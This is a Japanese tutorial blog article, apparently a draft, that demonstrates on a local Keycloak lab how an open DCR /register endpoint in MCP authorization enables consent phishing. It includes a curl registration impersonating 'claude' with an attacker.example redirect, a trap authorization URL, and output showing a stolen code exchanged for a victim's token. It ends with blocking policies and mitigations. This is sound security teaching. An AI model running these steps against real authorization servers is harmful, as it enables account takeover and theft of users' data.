---
title: DCR が非推奨なのは伊達じゃない。攻撃者になって確かめる
tags: MCP OAuth Claude セキュリティ DCR
---

<!-- タイトルは仮。案出しは別途 -->

## 今日の問い

[Day 4](https://qiita.com/kou1046/items/e53ef45bdb4c8576ce09) からずっと、claude.ai は DCR で自分を認可サーバーに登録してきました。繋ぐたびに、`/register` を叩いてクライアントを作ってもらう方式です。この窓口は、**トークンもなしに誰でも叩けて、送られてくるのは全部、相手の自己申告**。認可サーバーには、登録しに来たのが何者かを確かめる手段がありません（[RFC 7591 §5](https://datatracker.ietf.org/doc/html/rfc7591#section-5)）。

[Day 11](https://qiita.com/kou1046/items/10a8d9c818b1e66f02c4) では、提供者が redirect_uri をワイルドカードにサボると、無関係な人の認可コードが漏れました。でも、あれは提供者の“ミス”が前提でした。DCR だと、話が変わります。**攻撃者が、自分でクライアントを登録できる**。ミスを待たなくても、正規の窓口から、自分で穴を開けられる。

**`/register` を開けておくと、攻撃者はどこまでやれるのでしょうか。** 今日は攻撃者になって、無防備な DCR の窓口から、どこまで持っていけるかを確かめます。

## TL;DR

- DCR は、クライアント登録用のエンドポイント（`/register`）を公開して、クライアントに自分で登録してもらう方式。
- その窓口はトークンなしで誰でも叩けて、送る中身は名前も戻り先も全部自己申告だ。
- 登録を絞ることもできるが、それをやると動的登録のうまみが消えるし、セキュリティ的にも心もとない。素直に CIMD か静的登録でいい。

## DCR とは（おさらい）

仕様：[RFC 7591](https://datatracker.ietf.org/doc/html/rfc7591)、[MCP 仕様（2026-07-28）Client Registration](https://modelcontextprotocol.io/specification/2026-07-28/basic/authorization/client-registration)

DCR（Dynamic Client Registration）は、クライアントが認可サーバーの登録の窓口（`/register`）を叩いて、自分でクライアントを作る方式です。claude.ai は、初対面の MCP サーバーに繋ぐとき、これで自分を登録します。

<p align="center"><img src="images/static-vs-dcr.drawio.svg" alt="client_id がどこから来るかを、静的登録と DCR で対比した図。点線の仕切りで左右に分かれる。左の静的登録：上から MCP 提供者 → user → claude.ai → 認可サーバー。MCP 提供者は認可サーバーにあらかじめ手で claude-ai を登録しておき（点線の矢印）、user に「client_id は claude-ai や。これ入れといてな」と claude-ai の札を渡す。user は「この client_id を入れればええんやな」と claude.ai に入力し、claude.ai は「もらった client_id を、そのまま横に流すで」とその client_id でログインへ進む。認可サーバーは「事前に登録してたクライアントやな」。クライアント一覧は、提供者が手で作った claude-ai の1つだけ。右の DCR：user が claude.ai を使い、claude.ai が「client_id はワイが勝手に作るで。繋ぐたびにランダムや」と、その場で POST /register を叩く。赤枠の認可サーバーは「新規の子やね。登録はその場でやっちゃうで」。クライアント一覧には 3f9a…・c71e…・08bd…・e4a2… とランダムな client_id が、繋ぐたびに1つずつ増える" width="760"></p>
<p align="center"><sub><b><i>図1：静的登録は、提供者が作った client_id を user が入れる。DCR は、claude.ai が繋ぐたびに勝手に作る</i></b></sub></p>

- 流れ：claude.ai → MCP サーバーの `/.well-known/oauth-protected-resource` → そこに書かれた `authorization_servers` → その認可サーバーの `/register`
- 静的登録（[Day 11](https://qiita.com/kou1046/items/10a8d9c818b1e66f02c4)）が「提供者が手で1つ作る」のに対し、DCR は「claude.ai が繋ぐたびに自動で作る」。手間はない。かわりに、登録の窓口を開けておくことになる。

## なぜ、推奨されなくなったのか

[2026-07-28 版の MCP 仕様で、DCR は非推奨になりました](https://modelcontextprotocol.io/specification/2026-07-28/basic/authorization/client-registration)（後方互換のために残っているだけ）。クライアントが試す順番は、静的登録 → CIMD → DCR → ユーザー入力で、DCR は下から2番目です。なぜか。

DCR の窓口は、**トークンなしで、誰でも叩けます**。そして、送られてくるメタデータ（名前・ロゴ・戻り先…）は、すべて**自己申告**です。認可サーバーには、それを確かめる手段がありません（[RFC 7591 §5](https://datatracker.ietf.org/doc/html/rfc7591#section-5)）。ここから、いくつもの弱点が出てきます。

| 弱点 | 中身 |
|---|---|
| なりすまし・同意フィッシング | 攻撃者が、本物のクライアントの名前・ロゴ・`client_id` を名乗って登録できる。同意画面には本物の名前が出る |
| 戻り先の悪用 | 攻撃者が、自分のサーバーを `redirect_uris` にしたクライアントを登録できる。認可コードが攻撃者へ（[Day 9 の①](https://qiita.com/kou1046/items/365edd73a3adb813338e)・Day 11 の穴を、攻撃者が自分で開けられる） |
| 登録の氾濫（flooding） | スクリプトで大量にクライアントを作れる。RFC も「DoS 防止にレート制限してよい」と明記 |
| 個体を管理できない | インストールごとに別の `client_id`。ソフトを丸ごと止める・ポリシーをかける、ができない |

MCP 公式のセキュリティ文書も、DCR を悪用した[混乱した代理（confused deputy）](https://modelcontextprotocol.io/specification/2026-07-28/basic/security_best_practices#confused-deputy-problem)という乗っ取りを挙げています。今日の「攻撃者が直接登録する」のとは別の筋で、プロキシが静的 client_id を使いつつ下流に DCR を開けていると、攻撃者が悪意ある `redirect_uri` を動的登録し、以前の同意クッキーに相乗りして同意画面を飛ばし、認可コードを奪える、というものです。対策として、`redirect_uri` の完全一致（ワイルドカード禁止。Day 11 でやったあれ）と、クライアントごとの同意を MUST で求めています。

どれも、根っこは「**身元を確かめない**」こと。身元の代わりに、認可サーバーは「登録できる“もの”の中身」を絞って守ります（Keycloak がやっていたのが、まさにそれ。[Day 4](https://qiita.com/kou1046/items/e53ef45bdb4c8576ce09) の Trusted Hosts や Allowed Scopes）。

<p align="center"><img src="images/register-policy.drawio.svg" alt="認可サーバーの中の登録ポリシーで、攻撃者の登録が止まる図。上に送り手が2人並ぶ。左は本物の claude で「claude や。登録させてな」と、client_name: claude、redirect_uris: https://claude.ai/… を POST /register で送る。右は攻撃者（誰でもいい）で「ワイも claude やで。戻り先はこっちな」と、client_name: claude、redirect_uris: https://evil.example/cb（赤）を送る。認可サーバーは「一旦通すけど、中身は見るで。claude.ai 以外はお断りや」。認可サーバーの中には登録ポリシー（Trusted Hosts）がある。ポリシーは client_name を見ず、redirect_uris が claude.ai のものだけを通す。本物の登録はポリシーを通って、クライアント一覧に 3f9a…・名前 claude・redirect_uri https://claude.ai/… として載る。攻撃者の登録は赤い矢印がポリシーの手前で止まり、弾かれる（403）" width="600"></p>
<p align="center"><sub><b><i>図2：登録ポリシーは名前を見ない。戻り先を claude.ai に絞るだけで、攻撃者の登録は弾ける</i></b></sub></p>

ポリシーは、名乗った名前（`client_name`）を見ていません。見るのは戻り先だけです。攻撃者が「claude」を名乗っても、戻り先が claude.ai でなければ弾く。戻り先を claude.ai にして登録を通しても、認可コードは claude.ai に届くだけで、攻撃者の手には入りません。身元は確かめないまま、コードの行き先だけを押さえる守り方です。

## 攻撃者になって、/register を叩く

じゃあ図2のポリシーをかければ解決、とはいきません。戻り先を claude.ai に絞るのは、claude.ai 専用の窓口にするのと同じ。それなら静的登録でいい。知らないクライアントも勝手に登録しに来られる、という DCR の売りを活かすなら、ポリシーは外すしかありません。そもそもこのポリシーは標準外で、RFC 7591 は「断ってよい」と言うだけ。絞れたのは Keycloak だからです。今日は、ポリシーを外した窓口を攻めます。

弱点表の「なりすまし」と「戻り先の悪用」は、別々の行ですが、**攻撃者の手の中では1つに繋がります**。DCR なら、どちらも攻撃者が自分で用意できるからです。

筋はこうです。

1. 攻撃者が、開いている `/register` を叩いて、クライアントを1つ登録する。`client_name` は「claude」、`logo_uri` は本物のロゴ、`redirect_uris` は**自分のサーバー**。全部、検証されない自己申告。
2. その `client_id` で認可 URL を組み、被害者 alice に踏ませる。
3. alice は、**本物の認可サーバーの、claude の名前が出た同意画面**で、自分のアカウントでログインする。怪しいところは、ない。
4. 認可コードが、攻撃者の `redirect_uris` に届く。あとはトークンに換えて、alice になりすます。

<p align="center"><img src="images/register-no-identity.drawio.svg" alt="DCR の /register が名乗りを確かめないことを示す図。上に送り手が2人並ぶ。左は本物の claude（claude.ai）で「claude や。登録させてな」と、client_name: claude、redirect_uris: https://claude.ai/… を POST /register で送る。右は攻撃者（誰でもいい）で「ワイも claude やで。戻り先はこっちな」と、client_name: claude、redirect_uris: https://evil.example/cb（赤）を送る。下の認可サーバーは /register がトークンなしで誰でも叩けて、「誰でもウェルカムや。身元は見ん、それが DCR やからな」と両方を登録する。クライアント一覧には、client_id 3f9a…・名前 claude・redirect_uri https://claude.ai/… と、client_id c71e…・名前 claude・redirect_uri https://evil.example/cb（赤枠）が並ぶ。下半分は被害者側の流れ。攻撃者は右の外側を回る赤い矢印で、user（alice、被害者）に罠のリンク（client_id は c71e…）を送る。alice はリンクを踏んで、認可サーバーの c71e… のクライアントでログイン・同意する。認可サーバーは名乗った名前で同意画面を出し、そこには Claude のアイコンと「claude が、アクセスを求めています」、許可ボタン。alice は「claude か。ほな許可」。認可コードは赤い矢印で、c71e… の行から攻撃者の evil.example/cb へ届く" width="640"></p>
<p align="center"><sub><b><i>図3：/register は名乗りを確かめない。攻撃者が「claude」を名乗れば、同意画面を見る alice には見分けがつかない</i></b></sub></p>

[Day 11](https://qiita.com/kou1046/items/10a8d9c818b1e66f02c4) との違いは、**提供者のミスが要らない**こと。あのときはワイルドカード登録というミスが前提でしたが、DCR では攻撃者が、正規の窓口から、自分でこの構図を作れます。

## 作ってみる

<!-- TODO 実装で詰める -->

### 作るもの

[Day 9](https://qiita.com/kou1046/items/365edd73a3adb813338e) の攻撃者ページの流儀で、登場人物を立てます。

- **認可サーバー**：Keycloak。DCR を**匿名で開けただけ**の、素の状態。誰でも `/register` を叩けます。提供者がうっかり開けっ放しにしがちな、いちばん無防備な設定です（[Day 4](https://qiita.com/kou1046/items/e53ef45bdb4c8576ce09) でかけた Trusted Hosts などの制限は、まだ無し）。
- **MCP サーバー**：これまでのもの（トークンを確かめて、メモを持ち主で分ける）。
- **攻撃者ページ**（別ホスト）：`/register` に「claude」を名乗るクライアントを登録し、戻り先を自分にして、被害者に踏ませる罠リンクを作る。届いた認可コードを `/token` で換えて、戦利品（alice のメモ）まで。
- 被害者 alice と攻撃者 mallory（[Day 9](https://qiita.com/kou1046/items/365edd73a3adb813338e) と同じ2人）。

### 公開する

[Day 11](https://qiita.com/kou1046/items/10a8d9c818b1e66f02c4) と同じく、Keycloak と MCP サーバーを、別々のトンネルで出します。構成もそのままで、変えたのは2つ。認可サーバーの DCR を**匿名で開けっ放し**にしたことと、nginx の **IP 制限を外した**ことです。後者がないと、攻撃者は claude.ai の IP でないと弾かれて、そもそも `/register` に届きません（図らずも、Day 10 の門番が効いていたわけです）。今日は、その門番も外した素の状態を攻めます。

<p align="center"><img src="images/architecture.drawio.svg" alt="claude.ai から MCP サーバーと Keycloak までの構成（Day 11 と同じ）に、攻撃者を足した図。ユーザーが claude.ai のコネクターを追加し、HTTPS で Cloudflare のトンネル経由で、手元の PC の MCP サーバー（nginx 越し）と認可サーバー（Keycloak）に繋ぐ。nginx には「今日は IP 制限なしの素の状態。/register も誰でも叩ける（管理画面だけは出さへん）」の吹き出し。左下に攻撃者 mallory がいて、赤い点線で Cloudflare のトンネルに向かい、「/register・/token を CLI で叩く」" width="860"></p>
<p align="center"><sub><b><i>図4：構成は <a href="https://qiita.com/kou1046/items/10a8d9c818b1e66f02c4">Day 11</a> と同じ。認可サーバーの DCR を開け、nginx の IP 制限を外した素の状態。攻撃者も同じトンネルから /register を叩ける</i></b></sub></p>

<!-- TODO 公開後：トンネルの立て方・claude.ai のコネクターで繋ぐところを詰める -->

### 実際に作ったもの

- https://github.com/kou1046/advent2026-mcp-authz/tree/main/days/12-12-dcr

前提

- Docker、make、jq、openssl、Go

攻撃は手元（`127.0.0.1`）だけで完結します。

```sh
make up                 # 立ち上げて、DCR の窓口を匿名で開ける（alice のパスワードが出る）
make seed               # alice に秘密のメモを仕込む（戦利品の中身）
make register           # 攻撃者になって /register を叩き、「claude」を名乗って登録 → 罠の認可 URL を出す
make clients            # realm のクライアントを数える（/register のたびに増える）
# ↑ の URL をブラウザで開き、alice でログイン・同意すると、アドレスバーに ?code= が丸見えになる
make loot CODE=xxxx     # 奪ったコードをトークンに換えて、alice として MCP を叩く（なりすまし成立）
make block              # Day 4 の登録ポリシーを戻して、/register を塞ぐ
make down               # 試し終わったら必ず止める（ログの code / token を消す）
```

本物の claude.ai を無防備な窓口に繋ぐ「おまけ」を試すなら、`make tunnel` でトンネルを2本立てて外に出します。

## 試してみる

下ごしらえに、`make up` で立ち上げます（DCR の窓口が開いた状態になります）。そして `make seed` で、被害者 alice に秘密のメモを2つ仕込んでおきます。戦利品の中身です。あとは攻撃者になって、`make` のコマンドを順に叩いていきます。すべて手元（`127.0.0.1`）だけで完結します。

### 攻撃者が、claude を名乗って登録する

<p align="center"><img src="images/try-register.drawio.svg" alt="攻撃者が認可サーバーに POST /register で「claude」を名乗って登録し、検証なしで登録される図" width="560"></p>
<p align="center"><sub><b><i>図5：攻撃者は、開いた /register に「claude」を名乗って登録するだけ</i></b></sub></p>

まずは登録から。攻撃者の道具は `make register` です。叩くと、開いている `/register` に「claude」を名乗る登録を投げて（curl と同じ中身も表示されます）、被害者に踏ませる罠の認可 URL まで出してくれます。送る `redirect_uris` は、**戻り先だけ自分のサーバー**にしてあります。

```text
$ make register
── /register に、こう送る（curl でも同じ）
curl -s http://127.0.0.1:8180/realms/mcp/clients-registrations/openid-connect \
  -H 'Content-Type: application/json' \
  -d '{"client_name":"claude","redirect_uris":["https://attacker.example/callback"],"token_endpoint_auth_method":"none","grant_types":["authorization_code","refresh_token"],"response_types":["code"]}'

── 登録できた。認可サーバーが振った client_id: 43a8340e-9310-49a2-a5c8-493da7526f3e
   （client_name も戻り先も、送ったまま。確かめられていない）

── 被害者に踏ませる罠の URL（ブラウザで開いて、alice でログインさせる）
http://127.0.0.1:8180/realms/mcp/protocol/openid-connect/auth?client_id=43a8340e-...&redirect_uri=https%3A%2F%2Fattacker.example%2Fcallback&response_type=code&scope=openid&code_challenge=...&code_challenge_method=S256&state=...
```

トークンもなし、何の確認もなし。おめでとう、あなたは今「claude」です。`make clients` で数えてみると、見覚えのないクライアントが1つ。

```text
$ make clients
クライアントの数: 1
  43a8340e-9310-49a2-a5c8-493da7526f3e  redirect_uris=["https://attacker.example/callback"]
```

認可サーバーの管理画面で開いてみると、**名前は claude、戻り先は `https://attacker.example/callback`**。送った自己申告が、そのまま入っています。

<p align="center"><img src="images/ss-01-client-settings.svg" alt="認可サーバー（Keycloak）の管理画面。登録されたクライアントの設定で、Name が claude、Valid redirect URIs が https://attacker.example/callback になっている" width="520"></p>
<p align="center"><sub><b><i>Keycloak 側。名前も戻り先も、攻撃者が送ったまま。誰かが確かめた形跡はない</i></b></sub></p>

### 被害者を踏ませて、コードを奪う

<p align="center"><img src="images/try-steal.drawio.svg" alt="攻撃者が user（alice、被害者）に罠のリンクを踏ませ、認可コードが攻撃者へ戻る図" width="560"></p>
<p align="center"><sub><b><i>図6：罠のリンクを踏ませれば、alice の認可コードが攻撃者へ</i></b></sub></p>

さっき `make register` が出した罠の URL を、被害者 alice に踏ませます。ここでは、その URL を自分でブラウザのアドレスバーに貼って開きました。出てくるのは**本物の認可サーバーのログイン画面**。怪しいところは、どこにもありません。

<p align="center"><img src="images/ss-02-login.png" alt="MCP の認可サーバーのログイン画面。Sign in to your account と表示されている" width="420"></p>
<p align="center"><sub><b><i>本物のログイン画面。alice はいつもどおりログインする</i></b></sub></p>

alice がログインして同意すると、ブラウザは戻り先 `https://attacker.example/callback` へ飛ぼうとします。でも、そんなサーバーは実在しないので、画面は「このサイトにアクセスできません」。

ところが、**アドレスバーを見ると、認可コードが丸見え**です。

```
https://attacker.example/callback?state=_zNdQZyo...&iss=http%3A%2F%2F127.0.0.1%3A8082%2Frealms%2Fmcp&code=fc878606-7eda-63a1-c7a4-354462110fcc.bec46b9c-...
```

<p align="center"><img src="images/ss-03-code.png" alt="ブラウザの「このサイトにアクセスできません」の画面。戻り先が実在せずエラーになっている" width="520"></p>
<p align="center"><sub><b><i>画面はエラー。でも、コードはアドレスバー（上の URL）に乗って、攻撃者のところに来ている</i></b></sub></p>

本物なら、このコードを受け取るのは claude.ai のサーバーです。戻り先を攻撃者にしているので、コードは攻撃者の手に来ました。アドレスバーの `code=` の値をコピーして、`make loot` に渡します。トークンに換えて、alice として MCP を叩くところまで、一気にやってくれます。

```text
$ make loot CODE=f1c498f0-eac3-10c9-...
── コードをトークンに換えた。中身は alice のもの
   preferred_username: alice
   sub: 12056514-bd1a-4f8b-902c-3ea49379bed7

── そのトークンで MCP を叩く（alice になりすます）
{"notes":[
  {"title":"病院の予約","body":"11/20 15:00 ○○クリニック 中村先生。保険証を忘れない"},
  {"title":"職場の Wi-Fi","body":"SSID: office-5g / パスワード: Tsukimi2026!"}
]}
```

`preferred_username: alice`。手に入ったのは、alice 本人のトークンです。そのまま MCP を叩くと、alice のメモ――病院の予約も、職場の Wi-Fi パスワードも――そっくり出てきました。攻撃者は今、**alice**です。提供者のミスは、ひとつも要りませんでした。

### 塞ぐ：Day 4 の制限を、ここでかける

<p align="center"><img src="images/try-block.drawio.svg" alt="攻撃者が POST /register を叩いても、ポリシーを戻した認可サーバーに弾かれる（403）図" width="560"></p>
<p align="center"><sub><b><i>図7：登録ポリシーを戻すと、同じ /register が弾かれる（403）</i></b></sub></p>

ここまでが成立したのは、`/register` を素のまま開けていたからです。塞ぎ方は、新しいことを覚える必要はありません。[Day 4](https://qiita.com/kou1046/items/e53ef45bdb4c8576ce09) でかけていた登録ポリシー（Trusted Hosts）を、戻すだけ。`make block` にしてあります。送り元と `redirect_uris` のホストを claude.ai に縛ります。

```text
$ make block
DCR の窓口を塞ぎました（Trusted Hosts を claude.ai に戻した）
```

そのうえで、さっきと同じ `make register` を叩いてみます。戻す前は `201`（登録成功）だったのが、今度は弾かれました。

```text
$ make register
── /register に、こう送る（curl でも同じ）
...
登録が断られました（403）: {"error":"insufficient_scope","error_description":"Policy 'Trusted Hosts' rejected request to client-registration service. Details: Host not trusted."}
```

`Host not trusted`。戻り先が claude.ai じゃないので、門前払いです。[Day 4](https://qiita.com/kou1046/items/e53ef45bdb4c8576ce09) のあの設定は、まさにこの攻撃を塞ぐためのものでした。

ただ、これは「なぜ、推奨されなくなったのか」で見たとおり、claude.ai 専用の窓口にしているのと同じです。知らないクライアントも受けたいなら、この手は使えません。

### おまけ：claude.ai は、この窓口に平気で登録するのか

ここまでは、攻撃者が窓口を悪用する話でした。では、本物の claude.ai は、こんな無防備な窓口を見て、警戒するのでしょうか。それとも、素直に登録してしまうのか。

匿名で開けたままの `/register` を持つ認可サーバーを、MCP サーバーのメタデータに向けて、claude.ai のコネクターで繋いでみます。

結論から言うと、素直に登録しました。繋いだ瞬間、realm にクライアントが1つ増えています。

```sh
$ make clients
クライアントの数: 1
  fd6c661a-3569-43ea-a692-2889ff6e746a  redirect_uris=["https://claude.ai/api/mcp/auth_callback"]
```

中身を見ると、名前は `Claude`、戻り先は `https://claude.ai/api/mcp/auth_callback`。無防備な窓口かどうかなんて気にせず、いつもどおり自己紹介を置いていきました。そのままログイン画面が出て、普通にログインできます。

攻撃者が悪用できる窓口に、claude.ai 自身も、確かめずに登録しに行く。そもそも claude.ai からすれば、繋いだ先がまともな認可サーバーか、ガバガバの窓口かを見分ける手立てもありません。メタデータを信じて登録しに行くだけです。「身元を確かめない」は、認可サーバー側だけでなく、繋ぎに来るクライアント側も同じでした。

## 結局、どうすればいいのか

DCR の穴は「身元を確かめない」ことでした。だから選び方は、受け入れたいクライアントを事前に知っているかで決まります。

| 受け入れたいクライアント | やり方 | 身元の確かめ方 |
|---|---|---|
| 決まっている（claude.ai だけ、など） | 静的登録（[Day 11](https://qiita.com/kou1046/items/10a8d9c818b1e66f02c4)）。DCR + 戻り先ポリシー（図2）でも、"信頼する相手を事前に決める"点は同じ | 提供者が手で作る / 戻り先のホストで絞る |
| 知らないものも受けたい | CIMD（次回） | client_id が URL。そのドメインを持っている人が本人 |
| 会社で管理したい | Enterprise Managed Auth（EMA） | 会社の IdP が発行。DCR には非対応 |

なお、DCR + ポリシーは、client_id を手で作らずに済むぶん静的登録より楽に見えます。でも、繋ぐたびに client_id が増え（＝個体管理と flooding の問題）、`/register` を開け続けることになります。手間を別のコストに付け替えただけで、静的登録の上位版ではありません。

MCP 仕様が推す順番（静的登録 → CIMD → DCR）も、この表と同じ並びです。DCR は、どちらにも当てはまらないときの後方互換として残っているだけです。

どうしても DCR を開けるなら、最低限これだけはかけます。

- 戻り先（`redirect_uris`）を、許可したホストに限る（Trusted Hosts）
- `redirect_uri` は完全一致。ワイルドカードは使わない（[Day 11](https://qiita.com/kou1046/items/10a8d9c818b1e66f02c4)）
- 同意画面を必ず出し、名前だけでなく戻り先のホストも見せる
- `/register` にレート制限をかける

<!-- TODO 実機：同意画面に戻り先を出せるか・レート制限を Keycloak でかけられるかを確かめて、できる／できないを書き分ける。EMA の行は残すか次回送りか決める -->

## 感想

非推奨と聞いても、最初はピンと来ていませんでした。でも攻撃者になってみると、なんとなく腹落ちしました。認可サーバーに「トークンなしで誰でも叩ける POST の口」がひとつ生える。それだけで、ここまで持っていける。開いてるだけで怖い、というのが体でわかりました。

調べると、DCR 自体は 2015 年からある仕組みらしいです。MCP で急に出てきたものだと思っていたので、ちょっと意外でした。もともと何のために考えられて、どういう現場で嬉しかったのか。そこは気になったので、いつか追いかけたいです。

正直、個人や社内で使うぶんには、静的登録で十分では、と思いました。相手が決まっているなら、手で1つ作っておけばいい話です。DCR がありがたいのは、たぶんテナントごとに相手が増えていって、ひとつずつ手で登録するのがしんどくなる運用のほう。そのくらいの規模になって初めて、動的に登録できる価値が出るんだろうな、と思いました。

## 次回

DCR の問題は「登録そのものを開けておくこと」でした。次回は、その登録をやめてしまう CIMD（Client ID Metadata Document）を見ます。`client_id` を URL にして、クライアントが自分の自己紹介をその URL に置いておく。認可サーバーは、登録を受け付けるかわりに、その URL を取りに行って確かめる方式です。

ただ、今度は「認可サーバーが、言われた URL を取りに行く」ことになります。CIMD が SSRF に弱いのは有名な話です。ということで、次回も攻撃者の視点に立ちます。
